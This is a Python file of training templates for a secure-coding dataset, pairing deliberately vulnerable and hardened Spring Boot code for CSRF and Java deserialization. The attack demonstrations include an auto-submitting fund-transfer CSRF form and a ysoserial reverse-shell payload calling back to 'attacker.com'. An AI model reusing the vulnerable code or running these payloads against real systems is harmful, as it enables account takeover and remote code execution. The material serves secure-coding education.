#!/usr/bin/env python3
"""
Complete Spring Boot Security Code Templates
Comprehensive Java/Spring implementations for all 16 vulnerability categories

Author: Scott Thornton, perfecXion.ai
Date: February 5, 2026
Purpose: Complete vulnerable + secure (3-tier) code templates for SecureCode dataset
"""

# =============================================================================
# CATEGORY 1: CSRF Protection (Cross-Site Request Forgery)
# CVE: N/A (CWE-352 pattern-based)
# OWASP: A01:2021 - Broken Access Control
# =============================================================================

CSRF_VULNERABLE = '''## Vulnerable Implementation

```java
// VULNERABLE: CSRF protection disabled for state-changing operations
package com.example.banking;

import org.springframework.context.annotation.Bean;
import org.springframework.context.annotation.Configuration;
import org.springframework.security.config.annotation.web.builders.HttpSecurity;
import org.springframework.security.config.annotation.web.configuration.EnableWebSecurity;
import org.springframework.security.web.SecurityFilterChain;
import org.springframework.web.bind.annotation.*;
import org.springframework.http.ResponseEntity;
import java.math.BigDecimal;

@Configuration
@EnableWebSecurity
public class SecurityConfig {

    @Bean
    public SecurityFilterChain filterChain(HttpSecurity http) throws Exception {
        http
            // VULNERABLE: CSRF protection completely disabled
            // All state-changing operations (POST, PUT, DELETE) accept requests
            // without validating CSRF tokens
            .csrf(csrf -> csrf.disable())

            .authorizeHttpRequests(auth -> auth
                .anyRequest().authenticated()
            );

        return http.build();
    }
}

@RestController
@RequestMapping("/api/banking")
public class BankingController {

    private final BankingService bankingService;

    public BankingController(BankingService bankingService) {
        this.bankingService = bankingService;
    }

    @PostMapping("/transfer")
    public ResponseEntity<?> transferFunds(@RequestBody TransferRequest request) {
        // VULNERABLE: No CSRF token validation
        // Attacker can force victim to execute this via forged request

        bankingService.transfer(
            request.getFromAccount(),
            request.getToAccount(),
            request.getAmount()
        );

        return ResponseEntity.ok("Transfer completed");
    }

    @PostMapping("/settings/email")
    public ResponseEntity<?> updateEmail(@RequestBody EmailUpdateRequest request) {
        // VULNERABLE: Account takeover via email change without CSRF protection
        bankingService.updateEmail(request.getEmail());
        return ResponseEntity.ok("Email updated");
    }
}
```

### Attack Demonstration

**Step 1: Attacker creates malicious website**
```html
<!-- Attacker hosts this on evil.com -->
<html>
<body>
<form id="csrf-form" action="https://victim-bank.com/api/banking/transfer" method="POST">
  <input type="hidden" name="fromAccount" value="victim-account-123" />
  <input type="hidden" name="toAccount" value="attacker-account-999" />
  <input type="hidden" name="amount" value="10000" />
</form>
<script>
  // Automatically submit when victim visits page
  document.getElementById('csrf-form').submit();
</script>
</body>
</html>
```

**Step 2: Victim visits attacker's page while logged into bank**
```bash
# Victim is authenticated to victim-bank.com (session cookie exists)
# Victim clicks link to evil.com
# Browser automatically includes session cookie in POST request
# Bank processes transfer without CSRF token validation
```

**Step 3: Account drained**
```bash
# Result: $10,000 transferred from victim to attacker
# Victim's session was hijacked via cross-site forged request
# No CSRF token required because protection was disabled
```

**Impact:**
- Unauthorized fund transfers draining victim accounts
- Account takeover via email/password changes
- Unauthorized purchases or transactions
- Any state-changing operation can be forced
'''

CSRF_SECURE = '''## Secure Implementation

### Tier 1: Critical Fix (5 min)

**Enable CSRF protection with token validation**

```java
// SECURE: CSRF protection enabled with token generation and validation
package com.example.banking;

import org.springframework.context.annotation.Bean;
import org.springframework.context.annotation.Configuration;
import org.springframework.security.config.annotation.web.builders.HttpSecurity;
import org.springframework.security.config.annotation.web.configuration.EnableWebSecurity;
import org.springframework.security.web.SecurityFilterChain;
import org.springframework.security.web.csrf.CookieCsrfTokenRepository;

@Configuration
@EnableWebSecurity
public class SecureSecurityConfig {

    @Bean
    public SecurityFilterChain filterChain(HttpSecurity http) throws Exception {
        http
            // ✅ SECURE: CSRF protection enabled (default behavior)
            // Spring Security automatically validates CSRF tokens on
            // POST, PUT, DELETE, PATCH requests
            .csrf(csrf -> csrf
                .csrfTokenRepository(CookieCsrfTokenRepository.withHttpOnlyFalse())
            )

            .authorizeHttpRequests(auth -> auth
                .anyRequest().authenticated()
            );

        return http.build();
    }
}

@RestController
@RequestMapping("/api/banking")
public class SecureBankingController {

    private final BankingService bankingService;

    public SecureBankingController(BankingService bankingService) {
        this.bankingService = bankingService;
    }

    @PostMapping("/transfer")
    public ResponseEntity<?> transferFunds(
            @RequestBody TransferRequest request,
            @RequestHeader("X-XSRF-TOKEN") String csrfToken) {

        // ✅ SECURE: Spring Security automatically validates CSRF token
        // Request rejected if X-XSRF-TOKEN header doesn't match server token

        bankingService.transfer(
            request.getFromAccount(),
            request.getToAccount(),
            request.getAmount()
        );

        return ResponseEntity.ok("Transfer completed");
    }
}
```

### Tier 2: Essential Defenses (15 min)

**Add SameSite cookies and custom token handling**

```java
// SECURE: Enhanced CSRF protection with SameSite cookies
package com.example.banking;

import org.springframework.context.annotation.Bean;
import org.springframework.context.annotation.Configuration;
import org.springframework.security.config.annotation.web.builders.HttpSecurity;
import org.springframework.security.config.annotation.web.configuration.EnableWebSecurity;
import org.springframework.security.web.SecurityFilterChain;
import org.springframework.security.web.csrf.CookieCsrfTokenRepository;
import org.springframework.security.web.csrf.CsrfTokenRequestHandler;
import org.springframework.security.web.csrf.XorCsrfTokenRequestAttributeHandler;
import org.springframework.web.servlet.config.annotation.CorsRegistry;
import org.springframework.web.servlet.config.annotation.WebMvcConfigurer;
import org.springframework.boot.web.servlet.server.CookieSameSiteSupplier;

@Configuration
@EnableWebSecurity
public class EnhancedSecurityConfig {

    @Bean
    public SecurityFilterChain filterChain(HttpSecurity http) throws Exception {

        // ✅ Use XOR CSRF token handler for breach attacks protection
        XorCsrfTokenRequestAttributeHandler csrfHandler =
            new XorCsrfTokenRequestAttributeHandler();
        csrfHandler.setCsrfRequestAttributeName("_csrf");

        http
            .csrf(csrf -> csrf
                .csrfTokenRepository(CookieCsrfTokenRepository.withHttpOnlyFalse())
                .csrfTokenRequestHandler(csrfHandler)
            )

            // ✅ Require HTTPS for all requests
            .requiresChannel(channel -> channel
                .anyRequest().requiresSecure()
            )

            .authorizeHttpRequests(auth -> auth
                .requestMatchers("/api/public/**").permitAll()
                .anyRequest().authenticated()
            );

        return http.build();
    }

    // ✅ Configure SameSite cookie attribute
    @Bean
    public CookieSameSiteSupplier applicationCookieSameSiteSupplier() {
        return CookieSameSiteSupplier.ofStrict()
            .whenHasName("XSRF-TOKEN")
            .whenHasName("JSESSIONID");
    }

    // ✅ Strict CORS configuration
    @Bean
    public WebMvcConfigurer corsConfigurer() {
        return new WebMvcConfigurer() {
            @Override
            public void addCorsMappings(CorsRegistry registry) {
                registry.addMapping("/api/**")
                    .allowedOrigins("https://trusted-domain.com")
                    .allowedMethods("GET", "POST", "PUT", "DELETE")
                    .allowCredentials(true)
                    .maxAge(3600);
            }
        };
    }
}

// application.properties
/*
# ✅ Secure cookie configuration
server.servlet.session.cookie.http-only=true
server.servlet.session.cookie.secure=true
server.servlet.session.cookie.same-site=strict
server.servlet.session.timeout=30m

# ✅ Force HTTPS
server.ssl.enabled=true
server.port=8443
*/
```

### Tier 3: Production Hardening (30 min)

**Add monitoring, double-submit cookie pattern, and testing**

```java
// SECURE: Production-ready CSRF protection with monitoring
package com.example.banking;

import org.springframework.security.web.csrf.CsrfToken;
import org.springframework.security.web.csrf.CsrfTokenRepository;
import org.springframework.web.filter.OncePerRequestFilter;
import org.slf4j.Logger;
import org.slf4j.LoggerFactory;
import io.micrometer.core.instrument.Counter;
import io.micrometer.core.instrument.MeterRegistry;
import javax.servlet.FilterChain;
import javax.servlet.http.HttpServletRequest;
import javax.servlet.http.HttpServletResponse;

@Component
public class CsrfMonitoringFilter extends OncePerRequestFilter {

    private static final Logger log = LoggerFactory.getLogger(CsrfMonitoringFilter.class);
    private final Counter csrfViolationCounter;
    private final Counter csrfTokenMissingCounter;

    public CsrfMonitoringFilter(MeterRegistry registry) {
        this.csrfViolationCounter = Counter.builder("security.csrf.violations")
            .description("CSRF token validation failures")
            .register(registry);

        this.csrfTokenMissingCounter = Counter.builder("security.csrf.token_missing")
            .description("Requests missing CSRF tokens")
            .register(registry);
    }

    @Override
    protected void doFilterInternal(
            HttpServletRequest request,
            HttpServletResponse response,
            FilterChain filterChain) throws Exception {

        String method = request.getMethod();
        boolean isStateChanging = method.equals("POST") ||
                                  method.equals("PUT") ||
                                  method.equals("DELETE") ||
                                  method.equals("PATCH");

        if (isStateChanging) {
            String csrfHeader = request.getHeader("X-XSRF-TOKEN");
            CsrfToken csrfToken = (CsrfToken) request.getAttribute(CsrfToken.class.getName());

            if (csrfHeader == null) {
                csrfTokenMissingCounter.increment();

                log.warn("CSRF token missing - Method: {}, Path: {}, IP: {}, User-Agent: {}",
                    method,
                    request.getRequestURI(),
                    request.getRemoteAddr(),
                    request.getHeader("User-Agent"));
            }
            else if (csrfToken != null && !csrfHeader.equals(csrfToken.getToken())) {
                csrfViolationCounter.increment();

                log.error("CSRF token mismatch - Method: {}, Path: {}, IP: {}, Expected: {}..., Received: {}...",
                    method,
                    request.getRequestURI(),
                    request.getRemoteAddr(),
                    csrfToken.getToken().substring(0, 8),
                    csrfHeader.substring(0, 8));
            }
        }

        filterChain.doFilter(request, response);
    }
}

// SECURE: CSRF token endpoint for SPAs
@RestController
@RequestMapping("/api/csrf")
public class CsrfController {

    @GetMapping("/token")
    public CsrfToken csrfToken(CsrfToken token) {
        // ✅ Expose CSRF token to JavaScript clients
        // Token is automatically provided by Spring Security
        return token;
    }
}

// SECURE: Integration tests for CSRF protection
package com.example.banking;

import org.junit.jupiter.api.Test;
import org.springframework.beans.factory.annotation.Autowired;
import org.springframework.boot.test.autoconfigure.web.servlet.AutoConfigureMockMvc;
import org.springframework.boot.test.context.SpringBootTest;
import org.springframework.test.web.servlet.MockMvc;
import org.springframework.test.web.servlet.MvcResult;
import static org.springframework.test.web.servlet.request.MockMvcRequestBuilders.*;
import static org.springframework.test.web.servlet.result.MockMvcResultMatchers.*;
import static org.springframework.security.test.web.servlet.request.SecurityMockMvcRequestPostProcessors.csrf;

@SpringBootTest
@AutoConfigureMockMvc
public class CsrfProtectionTest {

    @Autowired
    private MockMvc mockMvc;

    @Test
    public void testPostRequestWithoutCsrfToken_ReturnsFor403() throws Exception {
        // ✅ VERIFY: Request without CSRF token is rejected
        mockMvc.perform(post("/api/banking/transfer")
                .contentType("application/json")
                .content("{\\"fromAccount\\":\\"123\\",\\"toAccount\\":\\"456\\",\\"amount\\":1000}"))
            .andExpect(status().isForbidden());
    }

    @Test
    public void testPostRequestWithValidCsrfToken_Succeeds() throws Exception {
        // ✅ VERIFY: Request with valid CSRF token is allowed
        mockMvc.perform(post("/api/banking/transfer")
                .with(csrf())  // Spring Security test helper adds valid token
                .contentType("application/json")
                .content("{\\"fromAccount\\":\\"123\\",\\"toAccount\\":\\"456\\",\\"amount\\":1000}"))
            .andExpect(status().isOk());
    }

    @Test
    public void testGetRequestsDoNotRequireCsrfToken() throws Exception {
        // ✅ VERIFY: GET requests don't require CSRF tokens (idempotent)
        mockMvc.perform(get("/api/banking/balance"))
            .andExpect(status().isOk());
    }

    @Test
    public void testCsrfTokenRotation() throws Exception {
        // ✅ VERIFY: CSRF token changes after authentication

        // Get initial token
        MvcResult result1 = mockMvc.perform(get("/api/csrf/token"))
            .andExpect(status().isOk())
            .andReturn();

        String token1 = extractTokenFromResponse(result1);

        // Authenticate
        mockMvc.perform(post("/api/auth/login")
                .with(csrf())
                .contentType("application/json")
                .content("{\\"username\\":\\"test\\",\\"password\\":\\"test\\"}"))
            .andExpect(status().isOk());

        // Get new token after auth
        MvcResult result2 = mockMvc.perform(get("/api/csrf/token"))
            .andExpect(status().isOk())
            .andReturn();

        String token2 = extractTokenFromResponse(result2);

        // Tokens should be different
        assertNotEquals(token1, token2, "CSRF token should rotate after authentication");
    }
}
```

**Incident Response Procedures:**

```markdown
## CSRF Attack Detection and Response

### Detection Indicators
1. High rate of 403 Forbidden responses on POST/PUT/DELETE endpoints
2. Requests with missing X-XSRF-TOKEN header
3. Requests with invalid/mismatched CSRF tokens
4. Unusual patterns of state-changing requests from same IP

### Immediate Actions
1. **Verify CSRF protection is enabled** in SecurityConfig
2. **Check for disabled endpoints** - ensure no controllers bypass CSRF
3. **Review logs** for suspicious POST/PUT/DELETE patterns
4. **Identify affected accounts** if unauthorized actions occurred

### Investigation Steps
1. Analyze application logs for CSRF violations
2. Review session IDs associated with suspicious requests
3. Check if attacker hosted malicious site (external referrers)
4. Identify scope of unauthorized actions (fund transfers, email changes, etc.)

### Remediation
1. **Ensure CSRF enabled** - remove .csrf().disable() if present
2. **Enforce SameSite cookies** - set to "Strict" or "Lax"
3. **Require HTTPS** - CSRF protection weakened over HTTP
4. **Review CORS config** - ensure only trusted origins allowed

### Post-Incident Hardening
1. Enable CSRF monitoring/alerting
2. Implement rate limiting on state-changing endpoints
3. Add MFA for high-risk operations
4. Security training on CSRF attack patterns
```
'''

# =============================================================================
# CATEGORY 2: Serialization (Java Deserialization Gadget Chains)
# CVE: CWE-502 pattern-based (Apache Commons Collections gadget chains)
# OWASP: A08:2021 - Software and Data Integrity Failures
# =============================================================================

SERIALIZATION_VULNERABLE = '''## Vulnerable Implementation

```java
// VULNERABLE: Unsafe Java deserialization of untrusted data
package com.example.session;

import org.springframework.web.bind.annotation.*;
import org.springframework.http.ResponseEntity;
import java.io.*;
import java.util.Base64;
import java.util.Map;

@RestController
@RequestMapping("/api/session")
public class SessionController {

    @PostMapping("/restore")
    public ResponseEntity<?> restoreSession(@RequestBody String sessionData) {

        try {
            // VULNERABLE: Deserializing user-controlled data
            // If Apache Commons Collections or other gadget libraries on classpath,
            // attacker can achieve RCE via deserialization gadget chains

            byte[] data = Base64.getDecoder().decode(sessionData);
            ByteArrayInputStream bis = new ByteArrayInputStream(data);
            ObjectInputStream ois = new ObjectInputStream(bis);

            // DANGER: Deserialization of untrusted data
            // Gadget chains can execute arbitrary code during deserialization
            Object session = ois.readObject();
            ois.close();

            // Process restored session
            if (session instanceof SessionData) {
                SessionData sessionObj = (SessionData) session;
                return ResponseEntity.ok(Map.of(
                    "restored", true,
                    "userId", sessionObj.getUserId()
                ));
            }

            return ResponseEntity.status(400).body("Invalid session format");

        } catch (Exception e) {
            return ResponseEntity.status(500).body("Restore failed");
        }
    }

    @PostMapping("/cache")
    public ResponseEntity<?> restoreCachedObject(@RequestParam String key,
                                                   @RequestBody String objectData) {
        try {
            // VULNERABLE: Deserializing cached objects from untrusted source
            byte[] data = Base64.getDecoder().decode(objectData);

            try (ObjectInputStream ois = new ObjectInputStream(
                    new ByteArrayInputStream(data))) {
                Object cached = ois.readObject();
                return ResponseEntity.ok(cached);
            }
        } catch (Exception e) {
            return ResponseEntity.status(500).body("Cache restore failed");
        }
    }
}

// Serializable session class
class SessionData implements Serializable {
    private static final long serialVersionUID = 1L;
    private Long userId;
    private String username;
    private Map<String, Object> attributes;

    public Long getUserId() { return userId; }
    public void setUserId(Long userId) { this.userId = userId; }
    public String getUsername() { return username; }
    public void setUsername(String username) { this.username = username; }
    public Map<String, Object> getAttributes() { return attributes; }
    public void setAttributes(Map<String, Object> attributes) { this.attributes = attributes; }
}
```

### Attack Demonstration

**Step 1: Identify vulnerable deserialization endpoint**
```bash
# Attacker identifies endpoint accepting serialized data
curl -X POST http://victim.com/api/session/restore \
  -H "Content-Type: application/json" \
  -d "{\\"sessionData\\": \\"[base64-encoded-data]\\"}"
```

**Step 2: Generate malicious serialized payload with ysoserial**
```bash
# Attacker uses ysoserial to generate RCE payload
# Requires Apache Commons Collections on victim's classpath

# Generate payload executing reverse shell
java -jar ysoserial.jar CommonsCollections6 \
  "bash -c 'bash -i >& /dev/tcp/attacker.com/4444 0>&1'" > payload.bin

# Base64 encode for HTTP transmission
base64 -w 0 payload.bin > payload.b64

# Alternative payloads for different gadget chains:
# CommonsCollections1, CommonsCollections3, CommonsCollections5
# Spring1, Spring2 (if Spring on classpath)
# Java Gadgets (JRE-only, no dependencies required)
```

**Step 3: Send malicious payload to trigger RCE**
```bash
# Attacker sends serialized gadget chain
PAYLOAD=$(cat payload.b64)

curl -X POST http://victim.com/api/session/restore \
  -H "Content-Type: application/json" \
  -d "{\\"sessionData\\": \\"$PAYLOAD\\"}"

# During deserialization of malicious object:
# 1. ObjectInputStream reads attacker-controlled bytes
# 2. Gadget chain triggers (e.g., TransformedMap invokes InvokerTransformer)
# 3. InvokerTransformer uses reflection to call Runtime.getRuntime().exec()
# 4. Attacker's command executes with application privileges
# 5. Reverse shell connects back to attacker
```

**Step 4: Post-exploitation**
```bash
# Attacker now has shell on victim server
# Can:
# - Read application.properties (database credentials, API keys)
# - Access file system (source code, user data)
# - Pivot to internal network
# - Install persistence mechanisms
```

**Common Gadget Libraries:**
- Apache Commons Collections 3.x (most common)
- Spring Framework (various versions)
- Groovy Runtime
- C3P0 JDBC Pool
- BeanShell
- Clojure
- JRE-only gadgets (no dependencies)

**Impact:**
- Remote Code Execution without authentication
- Complete server compromise
- Cannot be detected by WAF (serialized binary data)
- Works across HTTP/HTTPS
- Database credential theft
- Lateral movement to internal systems
'''

SERIALIZATION_SECURE = '''## Secure Implementation

### Tier 1: Critical Fix (5 min)

**Never deserialize untrusted data - use JSON instead**

```java
// SECURE: Use JSON instead of Java serialization
package com.example.session;

import org.springframework.web.bind.annotation.*;
import org.springframework.http.ResponseEntity;
import com.fasterxml.jackson.databind.ObjectMapper;
import com.fasterxml.jackson.databind.JsonNode;
import java.util.Map;

@RestController
@RequestMapping("/api/session")
public class SecureSessionController {

    private final ObjectMapper objectMapper = new ObjectMapper();

    @PostMapping("/restore")
    public ResponseEntity<?> restoreSession(@RequestBody SessionRequest request) {

        try {
            // ✅ SECURE: Use JSON deserialization instead of Java serialization
            // JSON cannot trigger gadget chains - no arbitrary code execution

            // Parse JSON safely
            SessionData session = objectMapper.readValue(
                request.getSessionData(),
                SessionData.class
            );

            // Validate before processing
            if (session.getUserId() == null || session.getUsername() == null) {
                return ResponseEntity.status(400).body("Invalid session data");
            }

            return ResponseEntity.ok(Map.of(
                "restored", true,
                "userId", session.getUserId()
            ));

        } catch (Exception e) {
            return ResponseEntity.status(400).body("Invalid JSON format");
        }
    }
}

// POJO (not Serializable) - cannot be used in gadget chains
class SessionData {
    private Long userId;
    private String username;
    private Map<String, String> attributes;

    // Getters/setters (not shown for brevity)
    public Long getUserId() { return userId; }
    public void setUserId(Long userId) { this.userId = userId; }
    public String getUsername() { return username; }
    public void setUsername(String username) { this.username = username; }
}

class SessionRequest {
    private String sessionData;  // JSON string
    public String getSessionData() { return sessionData; }
    public void setSessionData(String sessionData) { this.sessionData = sessionData; }
}
```

### Tier 2: Essential Defenses (15 min)

**If Java serialization is required, use object input filters**

```java
// SECURE: Restricted deserialization with object input filters (Java 9+)
package com.example.session;

import org.springframework.web.bind.annotation.*;
import java.io.*;
import java.util.Base64;
import java.util.Set;

@RestController
@RequestMapping("/api/session")
public class FilteredDeserializationController {

    // ✅ Allowlist of safe classes for deserialization
    private static final Set<String> ALLOWED_CLASSES = Set.of(
        "com.example.session.SessionData",
        "java.lang.Long",
        "java.lang.String",
        "java.util.HashMap"
    );

    @PostMapping("/restore")
    public ResponseEntity<?> restoreSession(@RequestBody String sessionData) {

        try {
            byte[] data = Base64.getDecoder().decode(sessionData);
            ByteArrayInputStream bis = new ByteArrayInputStream(data);

            // ✅ SECURE: Create ObjectInputStream with deserialization filter
            ObjectInputStream ois = new ObjectInputStream(bis) {
                @Override
                protected Class<?> resolveClass(ObjectStreamClass desc)
                        throws IOException, ClassNotFoundException {

                    String className = desc.getName();

                    // ✅ Allowlist validation - only permit safe classes
                    if (!isClassAllowed(className)) {
                        throw new InvalidClassException(
                            "Unauthorized deserialization attempt",
                            className
                        );
                    }

                    return super.resolveClass(desc);
                }
            };

            // ✅ Additional Java 9+ filter for depth/size limits
            ois.setObjectInputFilter(filterInfo -> {
                Class<?> clazz = filterInfo.serialClass();

                // Check class allowlist
                if (clazz != null && !isClassAllowed(clazz.getName())) {
                    return ObjectInputFilter.Status.REJECTED;
                }

                // Limit depth to prevent nested object attacks
                if (filterInfo.depth() > 10) {
                    return ObjectInputFilter.Status.REJECTED;
                }

                // Limit array size to prevent memory exhaustion
                if (filterInfo.arrayLength() > 1000) {
                    return ObjectInputFilter.Status.REJECTED;
                }

                return ObjectInputFilter.Status.ALLOWED;
            });

            Object session = ois.readObject();
            ois.close();

            return ResponseEntity.ok(session);

        } catch (InvalidClassException e) {
            // ✅ Log deserialization attack attempts
            log.error("Deserialization attack blocked: {}", e.getMessage());
            return ResponseEntity.status(400).body("Invalid object type");
        } catch (Exception e) {
            return ResponseEntity.status(500).body("Restore failed");
        }
    }

    private boolean isClassAllowed(String className) {
        // ✅ Allowlist check
        if (ALLOWED_CLASSES.contains(className)) {
            return true;
        }

        // ✅ Block known dangerous classes
        String[] blockedPrefixes = {
            "org.apache.commons.collections",
            "org.springframework.context",
            "com.sun.org.apache.xalan",
            "org.codehaus.groovy",
            "org.python.core",
            "bsh."
        };

        for (String prefix : blockedPrefixes) {
            if (className.startsWith(prefix)) {
                return false;
            }
        }

        return false;  // Deny by default
    }
}

// application.properties
/*
# ✅ Configure JVM-wide deserialization filter (Java 17+)
jdk.serialFilter=maxdepth=10;maxarray=1000;!org.apache.commons.collections.*;!org.springframework.context.*
*/
```

### Tier 3: Production Hardening (30 min)

**Add classpath scanning, monitoring, and signed serialization**

```java
// SECURE: Complete deserialization protection with monitoring
package com.example.security;

import org.springframework.stereotype.Component;
import org.springframework.boot.context.event.ApplicationReadyEvent;
import org.springframework.context.event.EventListener;
import org.springframework.core.io.Resource;
import org.springframework.core.io.support.PathMatchingResourcePatternResolver;
import org.slf4j.Logger;
import org.slf4j.LoggerFactory;
import io.micrometer.core.instrument.Counter;
import io.micrometer.core.instrument.MeterRegistry;
import java.util.Set;
import java.util.HashSet;

@Component
public class DeserializationSecurityMonitor {

    private static final Logger log = LoggerFactory.getLogger(DeserializationSecurityMonitor.class);
    private final Counter deserializationAttempts;
    private final Counter deserializationBlocked;
    private final Counter gadgetLibrariesDetected;

    // ✅ Known dangerous gadget libraries
    private static final Set<String> DANGEROUS_LIBRARIES = Set.of(
        "commons-collections-3",
        "commons-collections4",
        "spring-core",
        "groovy",
        "beanshell",
        "clojure",
        "commons-fileupload",
        "commons-io"
    );

    public DeserializationSecurityMonitor(MeterRegistry registry) {
        this.deserializationAttempts = Counter.builder("security.deserialization.attempts")
            .description("Total deserialization attempts")
            .register(registry);

        this.deserializationBlocked = Counter.builder("security.deserialization.blocked")
            .description("Blocked deserialization attempts")
            .register(registry);

        this.gadgetLibrariesDetected = Counter.builder("security.gadget_libraries.detected")
            .description("Dangerous gadget libraries on classpath")
            .register(registry);
    }

    // ✅ Scan classpath on startup for dangerous gadget libraries
    @EventListener(ApplicationReadyEvent.class)
    public void scanClasspathForGadgets() {
        log.info("Scanning classpath for deserialization gadget libraries...");

        try {
            PathMatchingResourcePatternResolver resolver =
                new PathMatchingResourcePatternResolver();

            Set<String> foundGadgets = new HashSet<>();

            // Check for Apache Commons Collections
            if (isClassPresent("org.apache.commons.collections.Transformer")) {
                foundGadgets.add("commons-collections-3");
            }
            if (isClassPresent("org.apache.commons.collections4.Transformer")) {
                foundGadgets.add("commons-collections4");
            }

            // Check for other gadget sources
            if (isClassPresent("org.springframework.context.support.ClassPathXmlApplicationContext")) {
                foundGadgets.add("spring-core");
            }
            if (isClassPresent("groovy.lang.GroovyShell")) {
                foundGadgets.add("groovy");
            }

            if (!foundGadgets.isEmpty()) {
                log.error("SECURITY ALERT: Deserialization gadget libraries detected on classpath:");
                for (String gadget : foundGadgets) {
                    log.error("  - {}", gadget);
                    gadgetLibrariesDetected.increment();
                }
                log.error("RECOMMENDATION: Remove these dependencies or ensure deserialization is completely disabled");
            } else {
                log.info("Classpath scan complete - no gadget libraries detected");
            }

        } catch (Exception e) {
            log.error("Failed to scan classpath for gadgets", e);
        }
    }

    private boolean isClassPresent(String className) {
        try {
            Class.forName(className);
            return true;
        } catch (ClassNotFoundException e) {
            return false;
        }
    }
}

// SECURE: Signed serialization for trusted contexts
package com.example.security;

import javax.crypto.Mac;
import javax.crypto.spec.SecretKeySpec;
import java.security.MessageDigest;
import java.util.Base64;
import java.util.Arrays;

@Component
public class SignedSerializationService {

    @Value("${serialization.signing.key}")
    private String signingKey;

    public String serializeAndSign(Object obj) throws Exception {
        // Serialize object
        ByteArrayOutputStream bos = new ByteArrayOutputStream();
        ObjectOutputStream oos = new ObjectOutputStream(bos);
        oos.writeObject(obj);
        oos.close();

        byte[] serialized = bos.toByteArray();

        // ✅ Sign serialized data with HMAC-SHA256
        Mac mac = Mac.getInstance("HmacSHA256");
        SecretKeySpec secretKey = new SecretKeySpec(
            signingKey.getBytes(),
            "HmacSHA256"
        );
        mac.init(secretKey);
        byte[] signature = mac.doFinal(serialized);

        // Combine: signature || serialized_data
        ByteArrayOutputStream combined = new ByteArrayOutputStream();
        combined.write(signature);
        combined.write(serialized);

        return Base64.getEncoder().encodeToString(combined.toByteArray());
    }

    public Object deserializeAndVerify(String signedData) throws Exception {
        byte[] combined = Base64.getDecoder().decode(signedData);

        // Extract signature and data
        byte[] signature = Arrays.copyOfRange(combined, 0, 32);  // SHA256 = 32 bytes
        byte[] serialized = Arrays.copyOfRange(combined, 32, combined.length);

        // ✅ Verify signature before deserialization
        Mac mac = Mac.getInstance("HmacSHA256");
        SecretKeySpec secretKey = new SecretKeySpec(
            signingKey.getBytes(),
            "HmacSHA256"
        );
        mac.init(secretKey);
        byte[] expectedSignature = mac.doFinal(serialized);

        if (!MessageDigest.isEqual(signature, expectedSignature)) {
            throw new SecurityException("Signature verification failed - data tampering detected");
        }

        // ✅ Signature valid - safe to deserialize
        ObjectInputStream ois = new ObjectInputStream(
            new ByteArrayInputStream(serialized)
        );
        return ois.readObject();
    }
}

// SECURE: Integration tests
@SpringBootTest
@AutoConfigureMockMvc
public class DeserializationSecurityTest {

    @Test
    public void testBlocksMaliciousClass() throws Exception {
        // ✅ VERIFY: Gadget chain classes are blocked

        // Attempt to deserialize InvokerTransformer (Commons Collections gadget)
        String maliciousPayload = generateMaliciousPayload();

        mockMvc.perform(post("/api/session/restore")
                .contentType("application/json")
                .content("{\\"sessionData\\": \\"" + maliciousPayload + "\\"}"))
            .andExpect(status().isBadRequest())
            .andExpect(content().string(containsString("Invalid object type")));
    }

    @Test
    public void testAllowsSafeClasses() throws Exception {
        // ✅ VERIFY: Allowlisted classes can be deserialized
        SessionData session = new SessionData();
        session.setUserId(123L);

        String safePayload = serializeToBase64(session);

        mockMvc.perform(post("/api/session/restore")
                .contentType("application/json")
                .content("{\\"sessionData\\": \\"" + safePayload + "\\"}"))
            .andExpect(status().isOk());
    }

    @Test
    public void testEnforcesDepthLimit() throws Exception {
        // ✅ VERIFY: Nested object depth is limited
        Object deeplyNested = createDeeplyNestedObject(50);  // 50 levels deep
        String payload = serializeToBase64(deeplyNested);

        mockMvc.perform(post("/api/session/restore")
                .contentType("application/json")
                .content("{\\"sessionData\\": \\"" + payload + "\\"}"))
            .andExpect(status().isBadRequest());
    }
}
```

**Incident Response Procedures:**

```markdown
## Deserialization Attack Detection and Response

### Detection Indicators
1. Unusual ObjectInputStream usage in application logs
2. ClassNotFoundException for Commons Collections classes
3. InvalidClassException for blocked gadget classes
4. Unexpected process execution (e.g., bash, curl spawned by Java process)
5. Outbound connections to unknown IPs from application server

### Immediate Actions
1. **Check for RCE** - inspect process list for suspicious children of Java process
2. **Review recent deserialization requests** - check POST data for Base64-encoded binary
3. **Scan for persistence** - look for cron jobs, startup scripts, SSH keys added
4. **Isolate affected systems** - segment from network if compromise suspected

### Investigation Steps
1. Analyze application logs for ObjectInputStream errors
2. Check network logs for outbound connections during attack window
3. Review file system changes (new files, modified configs)
4. Examine memory dumps for gadget chain artifacts
5. Identify entry point (which endpoint accepted serialized data)

### Remediation
1. **Replace Java serialization with JSON** - complete migration
2. **Add object input filters** - if serialization cannot be removed
3. **Remove gadget libraries** - eliminate Commons Collections, Groovy, etc.
4. **Network segmentation** - limit outbound connections from app servers
5. **WAF rules** - block requests with Base64-encoded serialized Java objects

### Post-Incident Hardening
1. Implement classpath scanning on startup
2. Enable deserialization monitoring/alerting
3. Conduct security code review for all serialization usage
4. Update dependencies to remove gadget libraries
```
'''

# ... Continue with remaining 13 categories in next section ...
